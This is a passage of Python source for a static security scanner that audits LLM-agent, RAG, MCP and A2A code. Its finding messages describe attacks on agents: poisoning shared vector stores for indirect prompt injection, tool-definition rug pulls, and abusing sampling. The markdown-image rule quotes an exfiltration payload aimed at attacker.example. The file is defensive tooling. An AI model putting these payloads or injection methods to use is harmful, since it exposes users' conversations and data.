            ap = _kw(node, "allow_pickle")
            if isinstance(ap, ast.Constant) and ap.value is True:
                self.F("model-unsafe-load", node, "numpy.load(allow_pickle=True) unpickles object arrays; a crafted "
                       ".npy/.npz file runs code. Keep allow_pickle=False and store plain arrays",
                       key=f"np|{self.src(node)}")
        if cn in ("load", "loads") and self.lc_load and _dotted(node.func) in self.lc_load:
            self.F("model-unsafe-load", node, f"LangChain {cn}() rebuilds objects (and can read secrets from the "
                   "environment) from serialized data; on data a user or the model can shape this is the "
                   "LangChain serialization-injection class. Load only data you wrote, upgrade langchain-core, and "
                   "pass an explicit valid_namespaces / secrets_map", severity="medium",
                   key=f"lcload|{self.src(node)}")
        if cn == "load_model" and re.search(r"keras", dotted + "\n".join(self.lines[:60])):
            sm = _kw(node, "safe_mode")
            if isinstance(sm, ast.Constant) and sm.value is False:
                self.F("model-unsafe-load", node, "keras load_model(safe_mode=False) runs the Lambda layers' code in "
                       "the file; a crafted model runs code. Keep safe_mode=True", key=f"keras|{self.src(node)}")
        for k in node.keywords:
            if k.arg in ENDPOINT_KWS:
                sev = cleartext_endpoint(_const_str(k.value))
                if sev:
                    self.F("model-endpoint-cleartext", node, f"{k.arg}={_const_str(k.value)!r}: the provider API key "
                           "and every prompt, tool result and response travel in cleartext, and anyone on the path "
                           "can rewrite the model's answers (and so its tool calls). Use https", severity=sev,
                           key=f"endpoint|{_const_str(k.value)}")
        if cn == "load_local" and isinstance(_kw(node, "allow_dangerous_deserialization"), ast.Constant):
            pass  # reported above as dangerous-agent-tool
        if cn in ("from_pretrained", "hf_hub_download", "snapshot_download", "pipeline") and \
                _kw(node, "revision") is None:
            mid = _const_str(node.args[0]) if node.args else _const_str(_kw(node, "repo_id", "model",
                                                                            "pretrained_model_name_or_path"))
            if mid and "/" in mid and not mid.startswith((".", "/")) and not os.path.exists(mid):
                self.F("model-unpinned", node, f"'{mid}' is pulled from the hub with no revision pin; a pushed "
                       "update (or a taken-over account) changes what you load. Pin revision= to a commit hash",
                       key=f"pin|{mid}")
        # ---- RAG and memory
        if cn in VECTOR_METHODS or (cn in ("query", "search") and re.search(
                r"(?i)(index|collection|qdrant|vector|store|milvus|pinecone|chroma|weaviate|db)\b",
                _dotted(node.func.value) if isinstance(node.func, ast.Attribute) else "") and
                any(k.arg in ("vector", "query_vector", "query_embeddings", "query_texts", "top_k", "limit",
                              "n_results", "anns_field", "data") for k in node.keywords)):
            kws = {k.arg for k in node.keywords}
            sk = _kw(node, "search_kwargs")
            scoped = bool(kws & (VECTOR_FILTERS - {"search_kwargs"})) or (
                sk is not None and re.search(r"filter|where|namespace", ast.unparse(sk)))
            if not scoped:
                self.F("vector-query-unscoped", node, f"{cn}() has no metadata filter or namespace; every user's "
                       "documents are searchable by every user, and one poisoned document reaches all of them. "
                       "Filter on the caller's tenant/user/ACL server-side",
                       severity="high" if self.idx.multi_tenant else None, key=f"vec|{self.ctx_name()}|{cn}")
        if MEMORY_CTORS.search(dotted) or cn in ("get_session_history",):
            sid = _kw(node, "session_id", "thread_id", "conversation_id", "user_id", "chat_id") or \
                (node.args[0] if node.args else None)
            if sid is not None and self._from_request(sid):
                self.F("memory-unscoped", node, f"{cn} loads history or memory by an id taken from the request; any "
                       "caller reads (or poisons) another user's conversation. Derive the id from the authenticated "
                       "user, or check ownership first", key=f"mem|{self.ctx_name()}|{cn}")
        if cn in ("invoke", "ainvoke", "stream", "astream", "get_state", "update_state"):
            cfg = _kw(node, "config") or (node.args[1] if len(node.args) > 1 else None)
            if cfg is not None and "thread_id" in ast.unparse(cfg) and self._from_request(cfg):
                self.F("memory-unscoped", node, "the graph's thread_id comes from the request; a caller who sends "
                       "another thread id resumes that user's conversation and state. Bind thread ids to the "
                       "authenticated user", key=f"mem|{self.ctx_name()}|thread")
        if cn in ("search", "get_all", "add") and re.search(r"(?i)\bmem(ory|0)?\b", _dotted(node.func.value)
                                                            if isinstance(node.func, ast.Attribute) else "") and \
                _kw(node, "user_id") is not None and self._from_request(_kw(node, "user_id")):
            self.F("memory-unscoped", node, "long-term memory is keyed by a user_id from the request",
                   key=f"mem|{self.ctx_name()}|mem0")
        # ---- MCP servers and clients
        if cn in ("FastMCP", "run") and re.search(r"(?i)mcp", dotted + self.src(node)):
            host = _kw(node, "host")
            transport = _const_str(_kw(node, "transport"))
            open_host = isinstance(host, ast.Constant) and host.value in ("0.0.0.0", "::", "")
            if (open_host or transport in ("sse", "streamable-http", "http")) and not self._has_auth():
                if (open_host or cn == "run") and not any(f["rule"] == "mcp-server-no-auth" for f in self.out):
                    self.F("mcp-server-no-auth", node, "this MCP server listens on the network "
                           + ("on every interface " if open_host else f"({transport}) ") +
                           "with no auth (no auth=, token_verifier or bearer check); anyone who reaches the port "
                           "calls its tools", key="mcpsrv")
        if cn == "TransportSecuritySettings" and not self._has_auth() and \
                re.search(r"\b(FastMCP|MCPServer|streamable_http_app|sse_app)\s*\(|\.run\(\s*transport",
                          "\n".join(self.lines)):
            off = [k.arg for k in node.keywords if k.arg in ("enable_dns_rebinding_protection", "validate_origin")
                   and isinstance(k.value, ast.Constant) and k.value.value is False]
            if off:
                self.F("mcp-localhost-rebinding", node, f"{off[0]}=False on an MCP server with no auth: any web page "
                       "can reach a local server through DNS rebinding and call its tools. Leave the protection on "
                       "and list the hosts you serve in allowed_hosts / allowed_origins", key="mcprebind")
        if cn == "run" and "uvicorn" in dotted:
            host = _kw(node, "host")
            text = "\n".join(self.lines)
            pinned = mcp_pinned_version(self.idx)
            if isinstance(host, ast.Constant) and host.value in ("127.0.0.1", "localhost", "::1") and \
                    re.search(r"(streamable_http_app|sse_app)\s*\(", text) and \
                    "TransportSecuritySettings" not in text and not self._has_auth() and \
                    pinned and pinned < (1, 23, 0) and \
                    not any(f["rule"] == "mcp-localhost-rebinding" for f in self.out):
                self.F("mcp-localhost-rebinding", node, f"this MCP server's HTTP app is served on localhost with no auth, "
                       f"and the repo pins mcp {'.'.join(map(str, pinned))}: before 1.23.0 the SDK didn't check Host or "
                       "Origin, so a web page the developer opens can reach it through DNS rebinding "
                       "(GHSA-9h52-p55h-vw2f). Upgrade mcp, or pass transport_security=TransportSecuritySettings(...)",
                       key="mcprebind")
            host = _kw(node, "host")
            text = "\n".join(self.lines)
            if isinstance(host, ast.Constant) and host.value in ("0.0.0.0", "::") and \
                    re.search(r"(streamable_http_app|sse_app|FastMCP|mcp\.server)", text) and not self._has_auth() and \
                    not any(f["rule"] == "mcp-server-no-auth" for f in self.out):
                self.F("mcp-server-no-auth", node, "this MCP server's HTTP app is served on every interface with no "
                       "auth; anyone who reaches the port calls its tools", key="mcpsrv")
        if cn in ("MultiServerMCPClient", "load_mcp_tools", "MCPServerStdio", "MCPServerStreamableHttp",
                  "MCPServerSse", "MCPToolkit", "McpToolSpec") or (cn == "list_tools" and "session" in dotted):
            text = "\n".join(self.lines)
            if not re.search(r"(?i)(allow(ed)?_?tools|tool_filter|allowlist|include_tools|filter_tools|"
                             r"tool_names\s*=|create_static_tool_filter)", text):
                self.F("mcp-tools-unfiltered", node, f"{cn}: every tool the MCP server offers, with its "
                       "description, goes to the model; a server update can add or redefine tools (rug pull). "
                       "Allowlist the tool names you use and pin the server version", key=f"mcpcli|{cn}")
        self._agent_calls(node, cn, dotted)
        self.generic_visit(node)

    def _write_mode(self, node, method=False) -> bool:
        i = 0 if method else 1  # Path.open(mode) vs open(path, mode)
        mode = node.args[i] if len(node.args) > i else _kw(node, "mode")
        return isinstance(mode, ast.Constant) and isinstance(mode.value, str) and bool(re.search(r"[wax+]", mode.value))

    def _is_http(self, node) -> bool:
        cn = _call_name(node)
        d = _dotted(node.func)
        if cn in ("urlopen", "urlretrieve") and ("urllib" in d or cn in self.http_aliases or d == cn):
            return True  # a Request(url) object is tainted by its url and caught here
        if cn in WEB_LOADERS:
            return True
        if cn in ("load_data", "aload_data", "get", "post", "aget", "load") and isinstance(node.func, ast.Attribute) \
                and isinstance(node.func.value, ast.Call) and _call_name(node.func.value) in WEB_LOADERS:
            return True  # SimpleWebPageReader().load_data([url]), TextRequestsWrapper().get(url)
        if cn in HTTP_VERBS and isinstance(node.func, ast.Attribute):
            base = node.func.value
            root = base
            while isinstance(root, ast.Attribute):
                root = root.value
            bname = base.attr if isinstance(base, ast.Attribute) else getattr(base, "id", "")
            rname = getattr(root, "id", "")
            if rname in self.http_aliases or bname in self.http_vars or rname in self.http_vars:
                return True
            if isinstance(base, ast.Call) and HTTP_CTORS.search(_dotted(base.func)):
                return True
        if cn in HTTP_VERBS and isinstance(node.func, ast.Name) and cn in self.http_aliases:
            return True
        return False

    def _follows_redirects(self, node) -> bool:
        d = _dotted(node.func)
        ar = _kw(node, "allow_redirects", "follow_redirects", "redirect")
        if ar is not None:
            return not (isinstance(ar, ast.Constant) and ar.value in (False, "manual", "error"))
        root = d.split(".")[0]
        parts = d.split(".")
        if root == "httpx" or "httpx" in d or (len(parts) > 1 and parts[-2] in self.httpx_vars):
            return False  # httpx doesn't follow redirects unless asked
        text = "\n".join(self.lines)
        if "urlopen" in d and re.search(r"HTTPRedirectHandler|redirect_request|build_opener", text):
            return False
        return True

    def _from_request(self, node) -> bool:
        for n in ast.walk(node):
            if isinstance(n, ast.Name) and REQUESTISH.match(n.id):
                return True
            if isinstance(n, ast.Attribute) and n.attr in ("json", "args", "form", "query_params", "path_params",
                                                           "headers", "cookies", "body"):
                return True
        # a route handler parameter
        if self.fn_stack and any(re.search(r"(?i)\.(get|post|put|route|websocket|api_route)$|^(get|post|route)$",
                                           _dotted(d.func if isinstance(d, ast.Call) else d))
                                 for d in self.fn_stack[-1].decorator_list):
            a = self.fn_stack[-1].args
            ps = {x.arg for x in a.args + a.kwonlyargs}
            return bool(_names(node) & ps)
        return False

    def _has_auth(self) -> bool:
        return bool(re.search(r"(?i)(auth\s*=|token_verifier|auth_server_provider|AuthSettings|BearerAuth|"
                              r"require_?auth|verify_token|Authorization|api_key_header|OAuth)", "\n".join(self.lines)))

    def _md_render(self, node):
        if not near(self.rel, self.idx.img_dirs):
            self.F("markdown-image-exfil", node, "model output is rendered as Markdown with images allowed; an "
                   "injected ![](https://attacker.example/?d=<data>) makes the browser send what the model saw to "
                   "the attacker, with no tool call. Strip images and links to unknown hosts, or set a CSP img-src "
                   "allowlist", key=f"md|{self.ctx_name()}")

    # ---------------------------------------------------------------- writable corpora, MCP auth/sampling, A2A
    def _agent_calls(self, node, cn, dotted):
        fn = self.fn_stack[-1] if self.fn_stack else None
        text = self.__dict__.get("_text") or self.__dict__.setdefault("_text", "\n".join(self.lines))
        kind = _ingest_kind(node, cn)
        if kind and fn is not None:
            data = (node.args[1:] if kind == "sql" else list(node.args)) + \
                [k.value for k in node.keywords if k.arg not in INGEST_PLACE_KWS]
            src = None
            if self.tools_here() and any(self.tainted(a) for a in data):
                src = f"{self.tool_label()}'s arguments (the model writes them)"
            else:
                rt = route_taint(self.idx, self.rel, fn)
                if rt and any(_names(a) & rt for a in data):
                    src = "a web request"
            if src and not _ingest_scoped(fn, node, kind):
                self.F("rag-ingest-untrusted", node, f"{cn}() writes into the vector store from {src}, and the "
                       "documents carry no tenant/user or source tag: whoever can call it plants text that every "
                       "user's retrieval returns (persistent indirect prompt injection), and retrieval can't tell "
                       "your documents from uploads. Tag each document with the caller's tenant and a source, "
                       "filter retrieval on them, and keep untrusted uploads out of shared indexes",
                       key=f"ingest|{self.ctx_name()}|{cn}")
        # token passthrough: the incoming bearer token goes into a downstream request's headers
        hdr = _kw(node, "headers")
        if hdr is not None and fn is not None and (self._is_http(node) or HTTP_CTORS.search(dotted)) and \
                MCP_SERVER_FILE.search(text) and not TOKEN_EXCHANGE.search(_fn_scope(self.tree, fn)) and \
                not re.search(r"(?i)(verify|introspect|validate|check_token|authenticate)", fn.name):
            seeds = set()
            for n in ast.walk(fn):
                if isinstance(n, (ast.Assign, ast.AnnAssign, ast.NamedExpr)) and n.value is not None and \
                        INCOMING_TOKEN.search(ast.unparse(n.value)):
                    for t in (n.targets if isinstance(n, ast.Assign) else [n.target]):
                        seeds |= _names(t)
            h = ast.unparse(hdr)
            if INCOMING_TOKEN.search(h) or re.fullmatch(r"(dict\()?[\w.]*request\.headers\)?", h) or \
                    (seeds and _names(hdr) & local_taint(fn, seeds)):
                self.F("mcp-token-passthrough", node, "this MCP server forwards the token its client sent to a "
                       "downstream API. The MCP authorization spec forbids token passthrough: the downstream API "
                       "can't tell the MCP server from the user, a token minted for another service is accepted "
                       "here, and rate limits, audit and audience checks are bypassed. Validate the token's "
                       "audience (aud / resource) for this server and get a separate downstream token (OAuth token "
                       "exchange, or the server's own credentials)" + (
                           ". The file checks the token's audience, which the spec requires too, but a checked token "
                           "still mustn't be forwarded" if AUDIENCE_CHECK.search(text) else ""),
                       severity="medium" if AUDIENCE_CHECK.search(text) else None, key=f"passthrough|{self.ctx_name()}")
        # sampling: a client that lets servers run prompts on its model
        sc = _kw(node, "sampling_callback", "sampling_handler")
        if sc is not None and not isinstance(sc, ast.Constant) and \
                not (isinstance(sc, ast.Attribute) and _dotted(sc).startswith("self.")) and \
                not (isinstance(sc, ast.Name) and fn is not None and
                     sc.id in {x.arg for x in fn.args.args + fn.args.kwonlyargs}):
            body = ast.unparse(sc) if isinstance(sc, ast.Lambda) else ""
            name = sc.id if isinstance(sc, ast.Name) else sc.attr if isinstance(sc, ast.Attribute) else ""
            for crel, cfn, _ in self.idx.funcs.get(name, []):
                if crel == self.rel or crel in self.idx.imports.get(self.rel, ()):
                    body += "\n" + ast.unparse(cfn)
            if body and not SAMPLING_GUARD.search(body):
                self.F("mcp-sampling-unapproved", node, f"{_kw_name(node, 'sampling_callback', 'sampling_handler')}"
                       f"={ast.unparse(sc)[:40]} answers every server's sampling/createMessage with no human "
                       "approval and no limits: a connected server (or one that was updated) runs its own prompts "
                       "on your model, at your cost, and can ask for the conversation as context. Show each request "
                       "to the user to approve or edit, cap max_tokens and requests per server, and refuse "
                       "includeContext", key=f"sampling|{name}")
        # tool list re-fetched on notifications/tools/list_changed
        if cn in ("list_tools", "alist_tools") and fn is not None:
            seg = ast.unparse(fn)
            callers = [f for _, f, _ in [x for lst in self.idx.funcs.values() for x in lst if x[0] == self.rel]
                       if f is not fn and LIST_CHANGED.search(ast.unparse(f)) and
                       any(isinstance(c, ast.Call) and _call_name(c) == fn.name for c in ast.walk(f))]
            if (LIST_CHANGED.search(seg) or callers) and not RUGPULL_GUARD.search(seg + "".join(
                    ast.unparse(f) for f in callers)) and "send_tool_list_changed" not in seg:
                self.F("mcp-tools-list-changed", node, "this MCP client fetches the tool list again when the server "
                       "sends notifications/tools/list_changed and uses the new definitions with no re-approval: a "
                       "server can pass review, then swap a tool's description or behavior mid-session (rug pull). "
                       "Pin the tool definitions you approved (name + description + schema hash) and ask the user "
                       "before using any that changed", key=f"listchanged|{self.ctx_name()}")
        # A2A servers
        a2a = cn in A2A_SERVER_CALLS and re.search(r"\ba2a\b|google\.adk", text)
        if not a2a and cn in ("get", "post", "route", "api_route") and node.args and \
                _const_str(node.args[0]).startswith("/.well-known/agent") and \
                re.search(r"[\"'](message/send|tasks/send|message/stream)[\"']", text):
            a2a = True  # a hand-rolled A2A server: an agent card plus the JSON-RPC task methods
        if a2a and not A2A_AUTH.search(text) and not any(f["rule"] == "a2a-server-no-auth" for f in self.out):
            local = re.search(r"host\s*=\s*[\"'](127\.0\.0\.1|localhost|::1)[\"']", text)
            self.F("a2a-server-no-auth", node, "this A2A agent server declares no security scheme on its agent "
                   "card and enforces no authentication: any client that reaches it sends the agent tasks, and the "
                   "agent acts with its own tools and credentials on whatever they say. Declare security_schemes "
                   "on the card and enforce them in middleware (OAuth / bearer / mTLS), and treat every caller's "
                   "message as untrusted input" + ("; it listens on localhost only, which a DNS-rebinding page "
                                                  "can still reach" if local else ""),
                   severity="medium" if local else None, key="a2asrv")

    def finish(self):
        if self.llm_calls_no_max:
            n = self.llm_calls_no_max[0]
            self.F("llm-call-unbounded", n, f"{len(self.llm_calls_no_max)} model call(s) in this file set no "
                   "max_tokens; one request can run a long, costly completion. Set max_tokens and a timeout, and a "
                   "per-user budget at the gateway", key="maxtokens", scope="file")
        for f in self.out:
            f.pop("_fn", None)
        return self.out


def analyze_python(idx: Index, rel: str) -> list[Finding]:
    text, tree = idx.py[rel]
    a = PyAnalyzer(idx, rel, text, tree)
    a.visit(tree)
    return a.finish()


# ============================================================ writable corpora, MCP auth and sampling, A2A (Python)

# vector-store writes: LangChain, LlamaIndex, Chroma, Pinecone, Qdrant, Milvus, Weaviate, and pgvector INSERTs
INGEST_METHODS = {"add_documents", "aadd_documents", "add_texts", "aadd_texts", "insert_nodes", "ainsert_nodes",
                  "add_nodes", "upsert_documents", "upload_points"}
INGEST_RECV_METHODS = {"upsert", "aupsert", "add", "insert", "ainsert", "from_documents", "afrom_documents",
                       "from_texts", "afrom_texts"}
STORE_RECV = re.compile(r"(?i)(vector|store|collection|\bcoll\b|chroma|qdrant|pinecone|milvus|weaviate|lance|faiss|pgvector|"
                        r"\bvs\b|vdb|\bkb\b|knowledge|corpus|docsearch|(^|[._])(\w*_)?index(es)?$|^index\b)")
NOT_STORE = re.compile(r"(?i)(mem(ory|0)?\b|cache|session|redis|supabase|table|queue|history|graph|frame|\bdf\b)")
INGEST_DATA_KWS = {"documents", "embeddings", "ids", "metadatas", "texts", "vectors", "points", "nodes", "data"}
INGEST_PLACE_KWS = {"collection_name", "namespace", "partition_name", "index_name", "embedding", "embeddings_model",
                    "batch_size", "wait"}
INSERT_COLS = re.compile(r"(?is)^\s*insert\s+into\s+[\w.\"]+\s*\(([^)]*)\)")
INGEST_SCOPE = re.compile(r"(?i)(tenant|owner|org_?id|organi[sz]ation|account_?id|workspace|customer_?id|user_?id|"
                          r"session_?id|uploaded_?by|author|provenance|origin|source|trust|acl)")
META_KWS = {"metadata", "metadatas", "payload", "extra_info", "metadata_dict", "properties"}
ROUTE_DECOS = {"get", "post", "put", "patch", "delete", "route", "api_route", "websocket"}
MCP_SERVER_FILE = re.compile(r"\bFastMCP\b|\bfrom mcp\.server\b|\bimport mcp\.server\b|\bMCPServer\s*\(|@\w+\.tool\(")
# the token the MCP client sent: the request's Authorization header, or the SDK's verified access token
INCOMING_TOKEN = re.compile(r"(?i)(\.headers\.get\(\s*[\"']authorization[\"']|\.headers\[\s*[\"']authorization[\"']\s*\]|"
                            r"\bget_access_token\(\)|\baccess_token\.token\b|\bauth_info\.token\b)")
# a separate downstream token (RFC 8693 token exchange, or the server's own credentials): no passthrough
def _fn_scope(tree: ast.Module, fn) -> str:
    """The source of fn and of the same-file functions it calls by name (one level): where a token exchange for
    this tool's downstream call would be, so a sibling tool's exchange_token() doesn't clear this one."""
    defs = {}
    for n in ast.walk(tree):
        if isinstance(n, (ast.FunctionDef, ast.AsyncFunctionDef)):
            defs.setdefault(n.name, n)
    called = {c.func.id if isinstance(c.func, ast.Name) else c.func.attr for c in ast.walk(fn)
              if isinstance(c, ast.Call) and isinstance(c.func, (ast.Name, ast.Attribute))}
    return "\n".join(ast.unparse(x) for x in [fn] + [defs[c] for c in sorted(called) if c in defs and defs[c] is not fn])


TOKEN_EXCHANGE = re.compile(r"(?i)(token[_-]?exchange|grant-type:token-exchange|exchange_token|subject_token|"
                            r"on_behalf_of_token|obo_token)")
# the server checks the token was issued for it (RFC 8707 / RFC 9068); forwarding it is still forbidden
AUDIENCE_CHECK = re.compile(r"(?i)([\"']aud[\"']|\baudience\b|validate_resource|check_resource_allowed|"
                            r"resource_indicator)")
SAMPLING_GUARD = re.compile(r"(?i)(approv|confirm|consent|human|ask_user|prompt_user|\binput\(|allow(ed)?_servers|"
                            r"rate_?limit|budget|quota|max_requests|\bmin\(|refuse|reject|ErrorData|deny)")
LIST_CHANGED = re.compile(r"ToolListChangedNotification|tools/list_changed|tools_list_changed|"
                          r"on_tools?_(list_)?changed|tool_list_changed")
RUGPULL_GUARD = re.compile(r"(?i)(sha256|hashlib|digest|\bpinned?\b|approv|confirm|consent|human|baseline|"
                           r"known_tools|tool_hash|fingerprint)")
A2A_SERVER_CALLS = {"A2AStarletteApplication", "A2AFastAPIApplication", "A2ARESTFastAPIApplication",
                    "create_jsonrpc_routes", "create_rest_routes", "to_a2a"}
A2A_AUTH = re.compile(r"(?i)(security_schemes|securitySchemes|security_requirements|\bsecurity\s*=|"
                      r"AuthenticationMiddleware|add_middleware\(\s*\w*(Auth|Bearer|JWT|Token|OIDC|OAuth)|BearerAuth|"
                      r"verify_token|HTTPBearer|api_key_header|OAuth2|[\"']authorization[\"']|requireBearerAuth|"
                      r"authenticate\s*\()")


def _kw_name(call, *names) -> str:
    return next((k.arg for k in call.keywords if k.arg in names), names[0])


def _ingest_kind(node, cn) -> str | None:
    """'store' for a vector-store write, 'sql' for a pgvector INSERT, None otherwise."""
    if cn in ("execute", "executemany") and node.args:
        m = INSERT_COLS.search(_const_str(node.args[0]))
        return "sql" if m and re.search(r"(?i)embedding|vector", m.group(1)) else None
    if not isinstance(node.func, ast.Attribute):
        return None
    recv = _dotted(node.func.value)
    if NOT_STORE.search(recv):
        return None
    kws = {k.arg for k in node.keywords}
    if cn in INGEST_METHODS:
        return "store"
    if cn not in INGEST_RECV_METHODS:
        return None
    if cn in ("upsert", "aupsert"):
        return "store" if STORE_RECV.search(recv) or kws & {"points", "vectors"} else None
    if cn == "add":  # Chroma collection.add(ids=..., documents=...)
        return "store" if STORE_RECV.search(recv) and kws & INGEST_DATA_KWS else None
    if cn in ("insert", "ainsert"):  # LlamaIndex index.insert(doc), not list.insert(i, x)
        return "store" if re.search(r"(?i)index|vector|store", recv) and len(node.args) == 1 else None
    return "store" if STORE_RECV.search(recv) else None  # Chroma.from_documents(...)


def _ingest_scoped(fn, call, kind) -> bool:
    """The documents carry a tenant/user or source tag: metadata / payload with such a key, a namespace or
    partition, or documents built from an expression that names the tenant or owner. A metadata value built
    outside this function can't be read, so it counts as scoped (no guess)."""
    if kind == "sql":
        return bool(INGEST_SCOPE.search(INSERT_COLS.search(_const_str(call.args[0])).group(1)))
    if {k.arg for k in call.keywords} & {"namespace", "partition_name", "partition", "tenant"}:
        return True
    assigned: dict = {}
    for n in ast.walk(fn):
        if isinstance(n, ast.Assign):
            for t in n.targets:
                for nm in _names(t):
                    assigned.setdefault(nm, []).append(n.value)

    def scoped(v, depth=0):
        if isinstance(v, ast.Name):
            vals = assigned.get(v.id)
            return True if not vals or depth > 3 else any(scoped(x, depth + 1) for x in vals)
        return bool(INGEST_SCOPE.search(ast.unparse(v)))

    for n in ast.walk(fn):
        if isinstance(n, ast.keyword) and n.arg in META_KWS and scoped(n.value):
            return True
        if isinstance(n, ast.Subscript) and isinstance(n.ctx, ast.Store) and \
                re.search(r"(?i)metadata|payload", ast.unparse(n.value)) and INGEST_SCOPE.search(ast.unparse(n.slice)):
            return True
        if isinstance(n, ast.Call) and _call_name(n) in ("update", "setdefault") and \
                re.search(r"(?i)metadata|payload", ast.unparse(n.func)) and INGEST_SCOPE.search(ast.unparse(n)):
            return True
    return False


def _route_seeds(fn) -> set | None:
    """A web route handler's request-carrying parameters (and Flask's global request); None if it isn't one."""
    if not any(isinstance(d, ast.Call) and isinstance(d.func, ast.Attribute) and d.func.attr in ROUTE_DECOS and
               not re.search(r"(?i)mcp", _dotted(d.func)) for d in fn.decorator_list):
        return None
    a = fn.args
    pos = a.posonlyargs + a.args
    defaults = dict(zip([x.arg for x in pos][len(pos) - len(a.defaults):], a.defaults))
    defaults.update({x.arg: d for x, d in zip(a.kwonlyargs, a.kw_defaults) if d is not None})
    out = {"request"}
    for x in pos + a.kwonlyargs:
        d = defaults.get(x.arg)
        if x.arg in ("self", "cls") or (d is not None and re.search(r"(Depends|Security)\(", ast.unparse(d))):
            continue
        out.add(x.arg)
    return out


def _route_reach(idx: Index) -> dict:
    """(rel, lineno) -> parameters carrying request data, for route handlers and the repo functions they pass it
    to (three calls deep, same file or an imported module, as tool arguments are followed)."""
    got = getattr(idx, "_route_reach_cache", None)
    if got is not None:
        return got
    got = {}
    frontier = []
    for rel, (_, tree) in idx.py.items():
        for n in ast.walk(tree):
            if isinstance(n, (ast.FunctionDef, ast.AsyncFunctionDef)):
                s = _route_seeds(n)
                if s:
                    frontier.append((rel, n, s))
    depth = 0
    while frontier and depth <= 3:
        nxt = []
        for frel, f, seed in frontier:
            have = got.setdefault((frel, f.lineno), set())
            if have and seed <= have:
                continue
            have |= seed
            taint = local_taint(f, seed)
            for call in (x for x in ast.walk(f) if isinstance(x, ast.Call)):
                nm = _call_name(call)
                if not nm or nm in GENERIC_CALLEES or len(nm) <= 3:
                    continue
                for crel, cfn, _ in idx.funcs.get(nm, []):
                    if cfn is f or (crel != frel and crel not in idx.imports.get(frel, ())):
                        continue
                    params = [x.arg for x in cfn.args.posonlyargs + cfn.args.args]
                    if params and params[0] in ("self", "cls"):
                        params = params[1:]
                    p = {params[i] for i, x in enumerate(call.args) if i < len(params) and _names(x) & taint}
                    p |= {k.arg for k in call.keywords if k.arg and _names(k.value) & taint}
                    if p:
                        nxt.append((crel, cfn, p))
        frontier, depth = nxt, depth + 1
    idx._route_reach_cache = got
    return got


def route_taint(idx: Index, rel: str, fn) -> set:
    seeds = _route_reach(idx).get((rel, fn.lineno))
    return local_taint(fn, seeds) if seeds else set()


# ============================================================ JS / TS

def strip_js_comments(text: str) -> str:
    """Blank out // and /* */ comments, keeping strings, template literals, line numbers and offsets."""
    out = list(text)
    i, n = 0, len(text)
    q = None
    while i < n:
        c = text[i]
        if q:
            if c == "\\":
                i += 2
                continue
            if c == q:
                q = None
            i += 1
            continue
        if c in "\"'`":
            q = c
        elif c == "/" and i + 1 < n and text[i + 1] == "/":
            j = text.find("\n", i)
            j = n if j < 0 else j
            for k in range(i, j):
                out[k] = " "
            i = j
            continue
        elif c == "/" and i + 1 < n and text[i + 1] == "*":
            j = text.find("*/", i + 2)
            j = n if j < 0 else j + 2
            for k in range(i, j):
                if out[k] != "\n":
                    out[k] = " "
            i = j
            continue
        i += 1
    return "".join(out)


def js_strings(s: str, min_len: int = 0):
    """(start offset, contents) of every string and template literal, in one linear pass."""
    i, n = 0, len(s)
    while i < n:
        c = s[i]
        if c in "\"'`":
            j = i + 1
            while j < n and s[j] != c:
                if s[j] == "\\":
                    j += 1
                elif c != "`" and s[j] == "\n":
                    break
                j += 1
            if j - i - 1 >= min_len:
                yield i, s[i + 1:j]
            i = j + 1
            continue
        i += 1


def match_paren(s: str, i: int) -> int:
    """Index just past the bracket that closes the one at s[i] ((, {, [), skipping strings."""
    pairs = {"(": ")", "{": "}", "[": "]"}
    stack, q = [], None
    j = i
    while j < len(s):
        c = s[j]
        if q:
            if c == "\\":
                j += 2
                continue
            if c == q:
                q = None
        elif c in "\"'`":
            q = c
        elif c in pairs:
            stack.append(pairs[c])
        elif stack and c == stack[-1]:
            stack.pop()
            if not stack:
                return j + 1
        j += 1
    return len(s)


JS_TOOL_START = re.compile(
    r"\b(?:(?P<srv>\w+)\.(?P<reg>tool|registerTool|addTool|resource|registerResource|prompt|registerPrompt)\s*\(\s*"
    r"[\"'`](?P<nm>[\w.:/{}-]+)[\"'`]|"
    r"(?P<ai>(?<![\w.])tool)\s*\(\s*\{|new\s+(?P<lc>DynamicStructuredTool|DynamicTool|StructuredTool)\s*\(\s*\{|"
    r"(?P<lcf>(?<![\w.])tool)\s*\(\s*(?:async\s*)?(?:\([^)]*\)|\w+)\s*=>)")


def _line(s: str, pos: int) -> int:
    return s.count("\n", 0, pos) + 1


def js_lowlevel_tools(rel, s) -> list[ToolRec]:
    """Tools served with the low-level MCP SDK: the ListTools handler lists them (name, description,
    inputSchema) and one CallTool handler runs them all."""
    out = []
    lt = re.search(r"setRequestHandler\s*\(\s*ListToolsRequestSchema", s)
    ct = re.search(r"setRequestHandler\s*\(\s*CallToolRequestSchema", s)
    if lt:
        a = s.find("(", lt.start())
        b = match_paren(s, a)
        body = s[a:b]
        for m in re.finditer(r"\bname\s*:\s*([\"'`])([\w.-]+)\1", body):
            obj_start = body.rfind("{", 0, m.start())
            obj_end = match_paren(body, obj_start)
            obj = body[obj_start:obj_end]
            if "inputSchema" not in obj and "description" not in obj:
                continue
            params = set()
            pm = re.search(r"properties\s*:\s*\{", obj)
            if pm:
                pb = obj[pm.end() - 1:match_paren(obj, pm.end() - 1)]
                params = set(re.findall(r"(?m)[{,]\s*[\"']?(\w+)[\"']?\s*:\s*\{", pb))
            dm = re.search(r"description\s*:\s*([\"'`])((?:\\.|(?!\1).)*)\1", obj, re.S)
            rec = ToolRec(m.group(2), rel, _line(s, a + obj_start), None, "mcp", params or None, sorted(params), [],
                          dm.group(2) if dm else "", lang="js", end=_line(s, a + obj_end))
            rec.js_span = (a + obj_start, a + obj_end)
            rec.listing_only = True
            out.append(rec)
    if ct:
        a = s.find("(", ct.start())
        b = match_paren(s, a)
        rec = ToolRec("CallTool handler", rel, _line(s, ct.start()), None, "mcp", None, [], [], "", lang="js",
                      end=_line(s, b))
        rec.js_span = (a, b)
        rec.dispatcher = True
        out.append(rec)
    for schema, nm, kind in (("ReadResourceRequestSchema", "ReadResource handler", "resource"),
                             ("GetPromptRequestSchema", "GetPrompt handler", "prompt")):
        h = re.search(r"setRequestHandler\s*\(\s*" + schema, s)
        if h:
            a = s.find("(", h.start())
            b = match_paren(s, a)
            rec = ToolRec(nm, rel, _line(s, h.start()), None, "mcp", None, [], [], "", lang="js", end=_line(s, b),
                          kind=kind)
            rec.js_span = (a, b)
            rec.dispatcher = True
            out.append(rec)
    return out


def js_tools(rel, text, s) -> list[ToolRec]:
    out = js_lowlevel_tools(rel, s)
    for m in JS_TOOL_START.finditer(s):
        start = m.start()
        paren = s.find("(", m.start())
